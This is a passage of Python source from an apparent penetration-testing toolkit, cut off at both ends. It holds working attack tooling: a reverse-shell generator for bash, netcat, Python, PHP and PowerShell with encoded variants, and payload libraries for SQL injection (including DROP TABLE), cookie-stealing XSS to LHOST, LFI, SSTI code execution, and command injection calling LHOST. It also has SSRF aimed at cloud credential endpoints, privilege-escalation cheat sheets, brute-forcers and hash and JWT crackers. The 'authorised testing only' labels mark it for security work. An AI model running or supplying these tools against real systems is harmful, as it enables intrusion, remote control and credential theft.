            _http_send(method, url, {param: "1" + p}, 15)
            if time.time() - t0 > 4.5:
                findings.append({"payload": p, "type": "time-based", "signal": "response delayed ~5s"})
                break
        return _ok(url=url, param=param, findings=findings,
                   verdict="command injection likely" if findings else "no command-injection signal")
    except Exception as e:
        return _err(e)


def bypass_403(url: str) -> dict:
    """Try classic 403/401 access-control bypasses (path tricks + spoofed headers)
    against a forbidden URL. Read-only GETs. Authorised targets only."""
    if not url:
        return _err("url required")
    if not re.match(r"https?://", url):
        url = "http://" + url
    parsed = urllib.parse.urlparse(url)
    base = "%s://%s" % (parsed.scheme, parsed.netloc)
    path = parsed.path or "/"
    try:
        base_status, _, _ = _http_send("GET", url, None, 8)
    except Exception as e:
        return _err(e)
    hits = []
    variants = [path + "/", path + "//", path + "/.", path + "/..;/", "/%2e" + path,
                "/./" + path.lstrip("/"), path + "..;/", path.upper(), path + "%20",
                path + "%09", path + "?", path + "#", path + ".json", path + "/~"]
    for v in variants:
        try:
            s, _, _ = _http_send("GET", base + v, None, 8)
            if s < 400 and s != base_status:
                hits.append({"method": "path", "variant": v, "status": s})
        except Exception:
            pass
    header_tricks = [{"X-Original-URL": path}, {"X-Rewrite-URL": path},
                     {"X-Forwarded-For": "127.0.0.1"}, {"X-Forwarded-Host": "127.0.0.1"},
                     {"X-Custom-IP-Authorization": "127.0.0.1"}, {"X-Originating-IP": "127.0.0.1"},
                     {"X-Remote-Addr": "127.0.0.1"}, {"Referer": base}]
    for h in header_tricks:
        try:
            s, _, _ = _http_send("GET", url, None, 8, headers=h)
            if s < 400 and s != base_status:
                k, val = next(iter(h.items()))
                hits.append({"method": "header", "variant": "%s: %s" % (k, val), "status": s})
        except Exception:
            pass
    return _ok(url=url, baseline_status=base_status, bypasses=hits, found=bool(hits),
               note="potential bypass(es) found — verify" if hits else "no bypass with these tricks")


_PARAM_WORDS = (
    "id page user username name q query search file path dir folder view show item cat category "
    "lang language debug test admin action cmd command exec func callback redirect url uri next "
    "return returnurl ret dest destination continue r u go out link site domain host ip port "
    "key token api_key apikey access auth session sid uid gid pid order sort by filter type mode "
    "format output template tpl include inc load data json xml ref referer source src img image "
    "doc document report export import date from to start end limit offset count num number page_id "
    "post_id product_id prod pid2 account email phone code pin otp hash sig signature val value"
).split()


def param_miner(url: str, method: str = "GET", wordlist_path: str = "") -> dict:
    """Discover hidden GET/POST parameters a page quietly accepts (Arjun-lite): fuzz
    param names and flag ones that reflect their value or change the response."""
    if not url:
        return _err("url required")
    words = _load_wordlist(wordlist_path, _PARAM_WORDS, 5000)
    rnd = "zz" + secrets.token_hex(4)
    try:
        _, base_text, _ = _http_send(method, url, {rnd: "1"}, 10)
    except Exception as e:
        return _err(e)
    base_len = len(base_text)
    hits = []

    def check(w):
        val = secrets.token_hex(3)
        try:
            _, text, _ = _http_send(method, url, {w: val}, 7)
        except Exception:
            return None
        if val in text:
            return {"param": w, "signal": "value reflected in response"}
        if abs(len(text) - base_len) > max(48, base_len * 0.05):
            return {"param": w, "signal": "response changed (len %d vs %d)" % (len(text), base_len)}
        return None

    with _cf.ThreadPoolExecutor(max_workers=20) as ex:
        for r in ex.map(check, words):
            if r:
                hits.append(r)
    return _ok(url=url, method=method.upper(), tested=len(words), found=hits, hit_count=len(hits))


def csrf_check(url: str) -> dict:
    """Pull a page's forms and flag missing anti-CSRF tokens + weak SameSite cookies."""
    if not url:
        return _err("url required")
    try:
        _, text, hdrs = _http_send("GET", url, None, 10)
    except Exception as e:
        return _err(e)
    forms = []
    for m in re.finditer(r"<form\b([^>]*)>(.*?)</form>", text, re.I | re.S):
        attrs, body = m.group(1), m.group(2)
        mm = re.search(r'method\s*=\s*["\']?(\w+)', attrs, re.I)
        meth = mm.group(1).upper() if mm else "GET"
        am = re.search(r'action\s*=\s*["\']([^"\']*)', attrs, re.I)
        tokens = re.findall(
            r'name\s*=\s*["\']([^"\']*(?:csrf|token|nonce|authenticity|xsrf)[^"\']*)["\']',
            body, re.I)
        forms.append({"method": meth, "action": (am.group(1) if am else "(self)"),
                      "has_csrf_token": bool(tokens), "token_fields": tokens})
    setc = hdrs.get("Set-Cookie", "") or hdrs.get("set-cookie", "")
    samesite = "present" if "samesite" in setc.lower() else ("MISSING" if setc else "no cookies set")
    issues = []
    for f in forms:
        if f["method"] == "POST" and not f["has_csrf_token"]:
            issues.append("POST form to '%s' has no CSRF token" % f["action"])
    if setc and samesite == "MISSING":
        issues.append("cookie(s) set without SameSite")
    return _ok(url=url, forms=forms, samesite=samesite, issues=issues or ["no obvious CSRF issues"])


def extract_ips(text: str) -> dict:
    """Pull every IPv4, IPv6 and CIDR out of pasted text (nmap output, logs, a
    scope list). De-duplicated and validated."""
    t = text or ""
    cidrs = sorted(set(re.findall(r"\b(?:\d{1,3}\.){3}\d{1,3}/\d{1,2}\b", t)))
    v4_raw = set(re.findall(r"\b(?:\d{1,3}\.){3}\d{1,3}\b", t))
    v4 = sorted((ip for ip in v4_raw if all(o.isdigit() and 0 <= int(o) <= 255 for o in ip.split("."))),
                key=lambda x: tuple(int(o) for o in x.split(".")))
    # IPv6: grab colon-hex candidates (incl. compressed '::' forms) and keep only the
    # ones that actually parse — this drops MACs and timestamps automatically.
    v6 = []
    for m in set(re.findall(r"(?<![:.\w])(?:[0-9a-fA-F]{0,4}:){2,}[0-9a-fA-F]{0,4}(?![:.\w])", t)):
        try:
            ipaddress.ip_address(m)
            v6.append(m)
        except ValueError:
            pass
    v6.sort()
    return _ok(ipv4=v4, ipv6=v6, cidrs=cidrs, count=len(v4) + len(v6))


# ===========================================================================
# PACK 1 — Exploitation & payloads
# ===========================================================================
def revshell(lhost: str = "", lport: int = 4444) -> dict:
    """Generate reverse-shell one-liners for many shells + matching listeners.
    Authorised testing / CTF only."""
    ip = (lhost or "LHOST").strip() or "LHOST"
    try:
        p = int(lport)
    except Exception:
        p = 4444
    shells = {
        "bash -i": f"bash -i >& /dev/tcp/{ip}/{p} 0>&1",
        "bash 196": f"0<&196;exec 196<>/dev/tcp/{ip}/{p}; sh <&196 >&196 2>&196",
        "sh": f"/bin/sh -i >& /dev/tcp/{ip}/{p} 0>&1",
        "nc": f"nc {ip} {p} -e /bin/sh",
        "nc mkfifo": f"rm /tmp/f;mkfifo /tmp/f;cat /tmp/f|/bin/sh -i 2>&1|nc {ip} {p} >/tmp/f",
        "python3": (f"python3 -c 'import socket,subprocess,os;s=socket.socket();"
                    f"s.connect((\"{ip}\",{p}));os.dup2(s.fileno(),0);os.dup2(s.fileno(),1);"
                    f"os.dup2(s.fileno(),2);import pty;pty.spawn(\"/bin/bash\")'"),
        "php": f"php -r '$sock=fsockopen(\"{ip}\",{p});exec(\"/bin/sh -i <&3 >&3 2>&3\");'",
        "perl": (f"perl -e 'use Socket;$i=\"{ip}\";$p={p};socket(S,PF_INET,SOCK_STREAM,getprotobyname(\"tcp\"));"
                 f"if(connect(S,sockaddr_in($p,inet_aton($i)))){{open(STDIN,\">&S\");open(STDOUT,\">&S\");"
                 f"open(STDERR,\">&S\");exec(\"/bin/sh -i\");}};'"),
        "ruby": f"ruby -rsocket -e'f=TCPSocket.open(\"{ip}\",{p}).to_i;exec sprintf(\"/bin/sh -i <&%d >&%d 2>&%d\",f,f,f)'",
        "powershell": (f"powershell -nop -c \"$c=New-Object System.Net.Sockets.TCPClient('{ip}',{p});"
                       f"$s=$c.GetStream();[byte[]]$b=0..65535|%{{0}};while(($i=$s.Read($b,0,$b.Length)) -ne 0)"
                       f"{{$d=(New-Object Text.ASCIIEncoding).GetString($b,0,$i);$r=(iex $d 2>&1|Out-String);"
                       f"$s2=([text.encoding]::ASCII).GetBytes($r+'PS '+(pwd).Path+'> ');$s.Write($s2,0,$s2.Length);"
                       f"$s.Flush()}};$c.Close()\""),
        "socat": f"socat TCP:{ip}:{p} EXEC:'/bin/sh',pty,stderr,setsid,sigint,sane",
    }
    listeners = {
        "nc": f"nc -lvnp {p}",
        "socat (pty/full tty)": f"socat -d -d TCP-LISTEN:{p},reuseaddr,fork FILE:`tty`,raw,echo=0",
        "pwncat": f"pwncat-cs -lp {p}",
        "metasploit": f"use exploit/multi/handler; set payload linux/x64/shell_reverse_tcp; set LHOST {ip}; set LPORT {p}; run",
    }
    enc_b64 = base64.b64encode(shells["bash -i"].encode()).decode()
    encoded = {
        "bash base64": f"echo {enc_b64}|base64 -d|bash",
        "url-encoded (bash)": urllib.parse.quote(shells["bash -i"], safe=""),
    }
    return _ok(lhost=ip, lport=p, shells=shells, listeners=listeners, encoded=encoded)


_PAYLOADS = {
    "sqli": [
        "' OR '1'='1", "' OR '1'='1'-- -", "\" OR \"\"=\"", "' OR 1=1-- -", "admin'-- -",
        "' UNION SELECT NULL-- -", "' UNION SELECT NULL,NULL-- -", "1' ORDER BY 1-- -",
        "' AND SLEEP(5)-- -", "' AND 1=CONVERT(int,@@version)-- -",
        "' UNION SELECT username,password FROM users-- -", "1'; DROP TABLE users-- -",
        "' OR '1'='1' /*", "') OR ('1'='1", "1 AND (SELECT 1 FROM(SELECT COUNT(*),CONCAT(version(),FLOOR(RAND(0)*2))x FROM information_schema.tables GROUP BY x)a)",
    ],
    "xss": [
        "<script>alert(1)</script>", "\"><script>alert(1)</script>", "<img src=x onerror=alert(1)>",
        "<svg onload=alert(1)>", "javascript:alert(1)", "'\"><svg/onload=alert(document.domain)>",
        "<body onload=alert(1)>", "<iframe src=javascript:alert(1)>",
        "<input autofocus onfocus=alert(1)>", "<details open ontoggle=alert(1)>",
        "<script>fetch('http://LHOST/?c='+document.cookie)</script>",
    ],
    "lfi": [
        "../../../../etc/passwd", "../../../../etc/passwd%00", "....//....//....//etc/passwd",
        "/etc/passwd", "php://filter/convert.base64-encode/resource=index.php",
        "php://filter/read=string.rot13/resource=index.php", "data://text/plain;base64,PD9waHAgc3lzdGVtKCRfR0VUWydjJ10pOz8+",
        "expect://id", "/proc/self/environ", "C:\\Windows\\System32\\drivers\\etc\\hosts",
        "..%2f..%2f..%2fetc%2fpasswd", "/var/log/apache2/access.log",
    ],
    "ssti": [
        "{{7*7}}", "${7*7}", "#{7*7}", "<%= 7*7 %>", "{{7*'7'}}",
        "{{config}}", "{{config.items()}}", "{{''.__class__.__mro__[1].__subclasses__()}}",
        "{{request.application.__globals__.__builtins__.__import__('os').popen('id').read()}}",
        "${T(java.lang.Runtime).getRuntime().exec('id')}", "*{7*7}", "{{ ''.__class__ }}",
    ],
    "cmdi": [
        "; id", "| id", "|| id", "& id", "&& id", "`id`", "$(id)", "; whoami",
        "| whoami", "%0aid", "\nid", "; ping -c 1 LHOST", "| nc LHOST 4444 -e /bin/sh",
        "; curl http://LHOST/x", "a;$(curl${IFS}LHOST)",
    ],
    "ssrf": [
        "http://127.0.0.1", "http://localhost/admin", "http://127.0.0.1:80", "http://[::1]/",
        "http://0.0.0.0:8080", "http://169.254.169.254/latest/meta-data/",
        "http://169.254.169.254/latest/meta-data/iam/security-credentials/",
        "http://metadata.google.internal/computeMetadata/v1/", "http://2130706433/",  # decimal 127.0.0.1
        "http://0x7f000001/", "http://127.0.0.1.nip.io", "file:///etc/passwd",
        "gopher://127.0.0.1:6379/_", "dict://127.0.0.1:11211/", "http://127.1/",
    ],
    "redirect": [
        "//evil.com", "https://evil.com", "/\\evil.com", "https:evil.com", "//evil.com/%2f..",
        "https://target.com@evil.com", "https://target.com.evil.com", "/%09/evil.com",
        "////evil.com", "https://evil.com%2f%2e%2e", "\\/\\/evil.com", "http://evil.com#target.com",
    ],
    "xxe": [
        "<?xml version=\"1.0\"?><!DOCTYPE r [<!ENTITY x SYSTEM \"file:///etc/passwd\">]><r>&x;</r>",
        "<?xml version=\"1.0\"?><!DOCTYPE r [<!ENTITY x SYSTEM \"http://LHOST/x\">]><r>&x;</r>",
        "<!DOCTYPE r [<!ENTITY % p SYSTEM \"http://LHOST/evil.dtd\">%p;]>",
        "<!DOCTYPE r [<!ENTITY x SYSTEM \"php://filter/convert.base64-encode/resource=index.php\">]><r>&x;</r>",
        "<!DOCTYPE r [<!ENTITY x SYSTEM \"expect://id\">]><r>&x;</r>",
    ],
}


def payloads(category: str = "") -> dict:
    """Curated attack-string library. No category → the list of categories.
    Replace LHOST with your own address. Authorised testing only."""
    cat = (category or "").strip().lower()
    if not cat:
        return _ok(categories=sorted(_PAYLOADS.keys()))
    if cat not in _PAYLOADS:
        return _err(f"unknown category '{cat}'. Options: {', '.join(sorted(_PAYLOADS))}")
    return _ok(category=cat, payloads=_PAYLOADS[cat])


_CHEATS = {
    "tty": (
        "# Upgrade a dumb shell to a full interactive TTY\n"
        "python3 -c 'import pty;pty.spawn(\"/bin/bash\")'\n"
        "python -c 'import pty;pty.spawn(\"/bin/bash\")'\n"
        "# then background with Ctrl-Z and on your box:\n"
        "stty raw -echo; fg\n"
        "# back in the shell:\n"
        "export TERM=xterm; export SHELL=/bin/bash\n"
        "stty rows 50 cols 200\n"
        "# alternatives:\n"
        "script /dev/null -c bash\n"
        "socat (on your box):  socat file:`tty`,raw,echo=0 TCP-LISTEN:4444\n"
    ),
    "privesc-linux": (
        "# Linux privilege-escalation quick checks\n"
        "id; sudo -l                      # sudo rights (GTFOBins!)\n"
        "find / -perm -4000 -type f 2>/dev/null   # SUID binaries\n"
        "getcap -r / 2>/dev/null          # capabilities\n"
        "cat /etc/crontab; ls -la /etc/cron.*     # cron jobs\n"
        "ps aux | grep root               # root processes\n"
        "uname -a; cat /etc/os-release    # kernel / distro (exploits)\n"
        "ss -tlnp; netstat -tlnp          # internal services\n"
        "cat ~/.bash_history; env         # creds / secrets\n"
        "ls -la /home/*; find / -writable -type d 2>/dev/null\n"
        "# upload & run: linpeas.sh, pspy\n"
    ),
    "privesc-windows": (
        "# Windows privilege-escalation quick checks\n"
        "whoami /priv                     # SeImpersonate -> Potato attacks\n"
        "whoami /groups\n"
        "systeminfo                       # patch level (WES-NG)\n"
        "net user; net localgroup administrators\n"
        "cmdkey /list                     # stored creds\n"
        "reg query HKLM\\SYSTEM\\CurrentControlSet\\Services  # unquoted paths\n"
        "wmic service get name,pathname,startmode | findstr /i auto\n"
        "schtasks /query /fo LIST /v      # scheduled tasks\n"
        "# AlwaysInstallElevated:\n"
        "reg query HKCU\\SOFTWARE\\Policies\\Microsoft\\Windows\\Installer /v AlwaysInstallElevated\n"
        "# upload & run: winPEAS.exe, PowerUp.ps1\n"
    ),
    "voip-webrtc": (
        "# How voice / VoIP & WebRTC calls connect -- and IP privacy\n"
        "\n"
        "Signalling vs media: an app first exchanges setup info through a server\n"
        "(who is calling, codecs, ICE candidates), then media (audio) flows either\n"
        "peer-to-peer or through a relay.\n"
        "\n"
        "ICE / STUN / TURN:\n"
        " - STUN: a peer asks a STUN server 'what is my public IP:port?' so two\n"
        "   peers behind NAT can try to talk directly (P2P). This is where a public\n"
        "   IP can be exposed to the OTHER peer in a pure P2P call.\n"
        " - TURN: a relay server in the middle. Media goes client->TURN->client, so\n"
        "   neither peer ever sees the other's real IP (costs the provider bandwidth).\n"
        "\n"
        "Discord and most modern chat apps: voice is NOT peer-to-peer -- it is\n"
        "relayed through their own voice servers (TURN-like). So other users CANNOT\n"
        "see your IP and you CANNOT see theirs. 'Discord IP resolver/puller' tools do\n"
        "not work on current Discord; they are overwhelmingly scams, malware or token\n"
        "stealers. Grabbing another person's IP without consent is doxxing and is out\n"
        "of scope for authorised testing.\n"
        "\n"
        "Browser WebRTC leak (a different issue): a web page using WebRTC can learn\n"
        "your LOCAL (and sometimes public) IP via ICE, even behind some VPNs. Test at\n"
        "browserleaks.com/webrtc; mitigate with a VPN that blocks it or by disabling\n"
        "WebRTC.\n"
        "\n"
        "Learn it legitimately (your own endpoints, with consent):\n"
        " - Packet-capture YOUR OWN traffic: Wireshark filter 'stun || turn', or\n"
        "   watch udp during a call, to see ICE negotiation and media on your machine.\n"
        " - Stand up your own TURN server (coturn) + a WebRTC demo page and compare\n"
        "   candidates with vs without TURN.\n"
        " - Use chrome://webrtc-internals to inspect a call you are part of.\n"
        "\n"
        "Defensive takeaways: use a VPN for P2P apps/games, prefer apps that relay\n"
        "media, run a WebRTC leak test, and never trust an 'IP puller' download.\n"
    ),
}


def cheatsheet(name: str = "") -> dict:
    n = (name or "").strip().lower()
    if not n:
        return _ok(sheets=sorted(_CHEATS.keys()))
    if n not in _CHEATS:
        return _err(f"unknown sheet '{n}'. Options: {', '.join(sorted(_CHEATS))}")
    return _ok(name=n, text=_CHEATS[n])


# ===========================================================================
# PACK 2 — Web enumeration
# ===========================================================================
_WEB_WORDS = (
    "admin administrator login logout register signup dashboard home index index.php index.html "
    "api api/v1 api/v2 app apps assets static css js images img uploads upload files file data backup "
    "backups bak old test testing dev development staging prod config config.php configuration settings "
    "setup install installer db database sql dump users user account accounts profile profiles admin.php "
    "adminer phpmyadmin pma mysql wp-admin wp-login.php wp-content wp-includes wordpress blog cms "
    "console shell cmd terminal portal secure private secret hidden internal intranet public tmp temp "
    "logs log debug status health info phpinfo.php server-status server-info robots.txt sitemap.xml "
    ".git .git/HEAD .env .htaccess .htpasswd .svn .ssh web.config crossdomain.xml favicon.ico readme "
    "readme.md license changelog docs documentation help support contact about news media download "
    "downloads images/uploads includes inc lib libs vendor node_modules src source cgi-bin scripts "
    "css/style.css js/app.js graphql graphiql swagger swagger-ui api-docs openapi actuator "
    "actuator/health metrics jenkins gitlab grafana kibana solr tomcat manager manager/html "
    "server search query report reports export import billing invoice payment payments checkout cart "
    "order orders product products category categories image video audio assets/js assets/css "
    "auth oauth token tokens session sessions reset forgot password passwd change verify activate "
    "mail email webmail roundcube squirrelmail owa exchange ftp sftp ssh vpn remote rdp panel cpanel "
    "whm plesk webmin monitor nagios zabbix prometheus elastic elasticsearch redis mongo mongodb "
    "staging-api beta v1 v2 v3 old-site legacy archive assets2 cdn files2 storage s3 bucket"
).split()

_SUBS = (
    "www mail ftp localhost webmail smtp pop ns1 ns2 webdisk cpanel whm autodiscover autoconfig "
    "m imap test ns blog pop3 dev www2 admin forum news vpn ns3 mail2 new mysql old lists support "
    "mobile mx static docs beta shop sql secure demo cdn api portal uat stage staging app git jenkins "
    "gitlab grafana kibana jira confluence wiki status monitor dashboard internal intranet proxy "
    "gateway auth sso login remote rdp citrix owa exchange lync teams chat help store assets img "
    "images video media files download uploads backup db database redis cache search elastic "
    "prometheus metrics ci cd build deploy test1 test2 qa sandbox preview edge origin"
).split()

_COMMON_PW = (
    "123456 password 123456789 12345678 12345 qwerty abc123 football 1234567 monkey letmein "
    "dragon 111111 baseball iloveyou trustno1 1234567890 sunshine master 123123 welcome shadow "
    "ashley passw0rd admin superman 696969 123321 mustang 1qaz2wsx michael football1 password1 "
    "password123 root toor administrator changeme secret love money freedom whatever qazwsx "
    "ninja azerty 000000 access flower hottie loveme zaq1zaq1 hello hello123 charlie donald "
    "qwertyuiop solo starwars test guest oracle postgres mysql user1 Password1 P@ssw0rd Passw0rd "
    "Welcome1 Welcome123 Summer2023 Winter2023 Spring2024 letmein123 admin123 root123 toor123 "
    "pass123 test123 default server company january february linux ubuntu kali"
).split()


def _load_wordlist(path: str, builtin: list, cap: int) -> list:
    path = (path or "").strip().strip('"')
    if path:
        try:
            with open(path, "r", encoding="utf-8", errors="ignore") as f:
                words, n = [], 0
                for line in f:
                    w = line.strip()
                    if w and not w.startswith("#"):
                        words.append(w)
                        n += 1
                        if n >= cap:
                            break
                return words
        except Exception:
            return builtin[:cap]
    return builtin[:cap]


def _probe_url(u, timeout):
    try:
        try:
            r = _open_url("GET", u, {"User-Agent": "Mozilla/5.0"}, None, timeout)
            code, ln = r.status, r.headers.get("Content-Length")
            try:
                r.read(0)
            except Exception:
                pass
        except urllib.error.HTTPError as he:
            code, ln = he.code, he.headers.get("Content-Length")
        return (code, ln)
    except Exception:
        return None


def dir_brute(url: str, wordlist_path: str = "", extensions: str = "",
              timeout: float = 4.0, max_words: int = 20000) -> dict:
    """Directory/file brute-force (gobuster-lite). Built-in wordlist unless you point
    to your own file (e.g. SecLists). Authorised targets only; bounded."""
    if not url:
        return _err("url required")
    if not re.match(r"https?://", url):
        url = "http://" + url
    base = url.rstrip("/")
    words = _load_wordlist(wordlist_path, _WEB_WORDS, max_words)
    exts = [e.strip().lstrip(".") for e in (extensions or "").split(",") if e.strip()]
    paths = []
    for w in words:
        paths.append(w)
        for e in exts:
            paths.append(f"{w}.{e}")
    if len(paths) > 60000:
        return _err(f"too many candidates ({len(paths)}); narrow the wordlist or extensions.")
    to = max(0.3, min(float(timeout or 4.0), 15.0))
    interesting = {200, 201, 202, 203, 204, 301, 302, 307, 308, 401, 403, 405, 500}
    hits = []

    def check(path):
        res = _probe_url(f"{base}/{path}", to)
        if res and res[0] in interesting:
            return {"path": "/" + path, "status": res[0], "length": res[1]}
        return None

    with _cf.ThreadPoolExecutor(max_workers=40) as ex:
        for r in ex.map(check, paths):
            if r:
                hits.append(r)
    hits.sort(key=lambda x: (x["status"], x["path"]))
    return _ok(url=base, tested=len(paths), hits=hits, hit_count=len(hits))


def subdomain_brute(domain: str, wordlist_path: str = "", max_words: int = 5000) -> dict:
    """Resolve sub.domain for each word in a list; report the ones that exist."""
    domain = (domain or "").strip().lstrip(".")
    if not domain:
        return _err("domain required")
    words = _load_wordlist(wordlist_path, _SUBS, max_words)
    found = []

    def check(sub):
        host = f"{sub}.{domain}"
        try:
            ip = socket.gethostbyname(host)
            return {"subdomain": host, "ip": ip}
        except Exception:
            return None

    with _cf.ThreadPoolExecutor(max_workers=60) as ex:
        for r in ex.map(check, words):
            if r:
                found.append(r)
    found.sort(key=lambda x: x["subdomain"])
    return _ok(domain=domain, tested=len(words), found=found, found_count=len(found))


def banner_grab(host: str, port: int, timeout: float = 4.0) -> dict:
    """Connect to a TCP port and read the service banner (HTTP probe on web ports)."""
    host = (host or "").strip()
    if not host:
        return _err("host required")
    try:
        p = int(port)
        ip = host if _is_ip(host) else _resolve(host)
        with socket.create_connection((ip, p), timeout=max(0.5, min(float(timeout or 4.0), 15.0))) as s:
            s.settimeout(timeout)
            if p in (80, 8080, 8000, 8888, 443, 8443):
                s.sendall(f"GET / HTTP/1.0\r\nHost: {host}\r\n\r\n".encode())
            try:
                data = s.recv(2048)
            except socket.timeout:
                data = b""
        return _ok(host=host, ip=ip, port=p,
                   banner=data.decode("utf-8", "replace").strip() or "(no banner received)")
    except Exception as e:
        return _err(e)


def nmap_parse(text: str) -> dict:
    """Parse pasted nmap output (normal or grepable) into a host/port/service table."""
    t = text or ""
    hosts = []
    cur = None
    for line in t.splitlines():
        m = re.search(r"Nmap scan report for (\S+)(?:\s+\(([\d.]+)\))?", line)
        if m:
            cur = {"host": m.group(1), "ip": m.group(2) or (m.group(1) if _is_ip(m.group(1)) else None), "ports": []}
            hosts.append(cur)
            continue
        pm = re.match(r"(\d+)/(tcp|udp)\s+(\w+)\s+(\S+)(?:\s+(.*))?", line.strip())
        if pm and cur is not None:
            cur["ports"].append({"port": int(pm.group(1)), "proto": pm.group(2),
                                 "state": pm.group(3), "service": pm.group(4),
                                 "version": (pm.group(5) or "").strip()})
    # grepable: "Host: 10.0.0.1 ()  Ports: 22/open/tcp//ssh///, 80/open/tcp//http//"
    if not hosts:
        for line in t.splitlines():
            hm = re.search(r"Host:\s+([\d.]+).*Ports:\s+(.*)", line)
            if hm:
                h = {"host": hm.group(1), "ip": hm.group(1), "ports": []}
                for seg in hm.group(2).split(","):
                    f = seg.strip().split("/")
                    if len(f) >= 5 and f[0].isdigit():
                        h["ports"].append({"port": int(f[0]), "state": f[1], "proto": f[2],
                                           "service": f[4], "version": (f[6] if len(f) > 6 else "")})
                hosts.append(h)
    return _ok(hosts=hosts, host_count=len(hosts))


# ===========================================================================
# PACK 3 — Offline cracking
# ===========================================================================
def _md4(data: bytes) -> bytes:
    """Pure-Python MD4 (for NTLM; hashlib's md4 is gone in modern OpenSSL builds)."""
    m = 0xFFFFFFFF

    def lrot(x, n):
        x &= m
        return ((x << n) | (x >> (32 - n))) & m

    msg = bytearray(data)
    ml = (len(msg) * 8) & 0xFFFFFFFFFFFFFFFF
    msg.append(0x80)
    while len(msg) % 64 != 56:
        msg.append(0)
    msg += struct.pack("<Q", ml)
    a, b, c, d = 0x67452301, 0xefcdab89, 0x98badcfe, 0x10325476
    for off in range(0, len(msg), 64):
        X = list(struct.unpack("<16I", msg[off:off + 64]))
        aa, bb, cc, dd = a, b, c, d

        def F(x, y, z):
            return (x & y) | (~x & z)

        def G(x, y, z):
            return (x & y) | (x & z) | (y & z)

        def H(x, y, z):
            return x ^ y ^ z

        for i in range(0, 16, 4):
            a = lrot(a + F(b, c, d) + X[i], 3)
            d = lrot(d + F(a, b, c) + X[i + 1], 7)
            c = lrot(c + F(d, a, b) + X[i + 2], 11)
            b = lrot(b + F(c, d, a) + X[i + 3], 19)
        for i in range(4):
            a = lrot(a + G(b, c, d) + X[i] + 0x5a827999, 3)
            d = lrot(d + G(a, b, c) + X[i + 4] + 0x5a827999, 5)
            c = lrot(c + G(d, a, b) + X[i + 8] + 0x5a827999, 9)
            b = lrot(b + G(c, d, a) + X[i + 12] + 0x5a827999, 13)
        for i in [0, 2, 1, 3]:
            a = lrot(a + H(b, c, d) + X[i] + 0x6ed9eba1, 3)
            d = lrot(d + H(a, b, c) + X[i + 8] + 0x6ed9eba1, 9)
            c = lrot(c + H(d, a, b) + X[i + 4] + 0x6ed9eba1, 11)
            b = lrot(b + H(c, d, a) + X[i + 12] + 0x6ed9eba1, 15)
        a = (a + aa) & m
        b = (b + bb) & m
        c = (c + cc) & m
        d = (d + dd) & m
    return struct.pack("<4I", a, b, c, d)


def _digest(word: str, algo: str) -> str:
    algo = algo.lower()
    if algo == "ntlm":
        return _md4(word.encode("utf-16-le")).hex()
    return hashlib.new(algo, word.encode("utf-8", "replace")).hexdigest()


def hash_crack(hash_value: str, algo: str = "md5", wordlist_path: str = "",
               max_words: int = 2_000_000) -> dict:
    """Dictionary-crack a hash offline. algo: md5, sha1, sha256, sha512, ntlm.
    Built-in small list unless you point to your own (e.g. rockyou.txt)."""
    target = (hash_value or "").strip().lower()
    if not target:
        return _err("hash required")
    algo = (algo or "md5").lower()
    if algo not in ("md5", "sha1", "sha256", "sha512", "ntlm"):
        return _err("algo must be md5, sha1, sha256, sha512 or ntlm")
    words = _load_wordlist(wordlist_path, _COMMON_PW, max_words)
    for i, w in enumerate(words):
        try:
            if _digest(w, algo) == target:
                return _ok(found=True, password=w, algo=algo, tried=i + 1)
        except Exception:
            continue
    return _ok(found=False, algo=algo, tried=len(words),
               note="not in this wordlist — try a bigger one (e.g. rockyou.txt via the file field)")


def jwt_crack(token: str, wordlist_path: str = "", max_words: int = 2_000_000) -> dict:
    """Brute the HMAC secret of an HS256/384/512 JWT offline."""
    parts = (token or "").strip().split(".")
    if len(parts) != 3:
        return _err("need a full token header.payload.signature")
    try:
        header = json.loads(base64.urlsafe_b64decode(_b64url_pad(parts[0])))
    except Exception as e:
        return _err(f"bad header: {e}")
    alg = str(header.get("alg", "")).lower()
    hmap = {"hs256": "sha256", "hs384": "sha384", "hs512": "sha512"}
    if alg not in hmap:
        return _err(f"alg is '{header.get('alg')}' — only HS256/384/512 are brute-forceable here")
    signing_input = f"{parts[0]}.{parts[1]}".encode()
    want = parts[2]
    hfun = hmap[alg]
    words = _load_wordlist(wordlist_path, _COMMON_PW, max_words)
    for i, secret in enumerate(words):
        mac = hmac.new(secret.encode(), signing_input, hfun).digest()
        if base64.urlsafe_b64encode(mac).decode().rstrip("=") == want:
            return _ok(found=True, secret=secret, alg=header.get("alg"), tried=i + 1)
    return _ok(found=False, alg=header.get("alg"), tried=len(words),
               note="secret not in this wordlist")


def _pollard_rho(n: int, budget: float = 5.0):
    if n % 2 == 0:
        return 2
    import random as _r
    start = time.time()
    while time.time() - start < budget:
        x = _r.randrange(2, n)
        y, c, d = x, _r.randrange(1, n), 1
        while d == 1:
            if time.time() - start > budget:
                return None
            x = (x * x + c) % n
            y = (y * y + c) % n
            y = (y * y + c) % n
            d = math.gcd(abs(x - y), n)
        if d != n:
            return d
    return None


def _factor(n: int, budget: float = 5.0):
    for p in (2, 3, 5, 7, 11, 13, 17, 19, 23, 29, 31, 37, 41, 43, 47):
        if n % p == 0:
            return p, n // p
    # small trial division
    i = 49
    lim = min(2_000_000, int(math.isqrt(n)) + 1)
    while i < lim:
        if n % i == 0:
            return i, n // i
        i += 2
    f = _pollard_rho(n, budget)
    if f and 1 < f < n:
        return f, n // f
    return None


def _wiener(n: int, e: int):
    """Wiener's attack: recover small private d from continued-fraction convergents of e/n."""
    def contfrac(a, b):
        while b:
            q = a // b
            yield q
            a, b = b, a - q * b

    def convergents(cf):
        n0, n1, d0, d1 = 0, 1, 1, 0
        for q in cf:
            n0, n1 = n1, q * n1 + n0
            d0, d1 = d1, q * d1 + d0
            yield n1, d1

    for k, d in convergents(contfrac(e, n)):
        if k == 0:
            continue
        if (e * d - 1) % k != 0:
            continue
        phi = (e * d - 1) // k
        s = n - phi + 1
        disc = s * s - 4 * n
        if disc >= 0:
            r = math.isqrt(disc)
            if r * r == disc and (s + r) % 2 == 0:
                return d
    return None


def rsa_ctf(n: str, e: str = "65537", c: str = "", budget: float = 6.0) -> dict:
    """RSA CTF helper: factor a small modulus (or Wiener on small d), compute the
    private key, and optionally decrypt a ciphertext integer."""
    def _int(x):
        x = str(x).strip()
        return int(x, 16) if x.lower().startswith("0x") else int(x)
    try:
        N = _int(n)
        E = _int(e or "65537")
    except Exception:
        return _err("n and e must be integers")
    out = {"n_bits": N.bit_length(), "e": E}
    fac = _factor(N, budget)
    if fac:
        p, q = fac
        phi = (p - 1) * (q - 1)
        try:
            d = pow(E, -1, phi)
        except Exception:
            return _err("e not invertible mod phi")
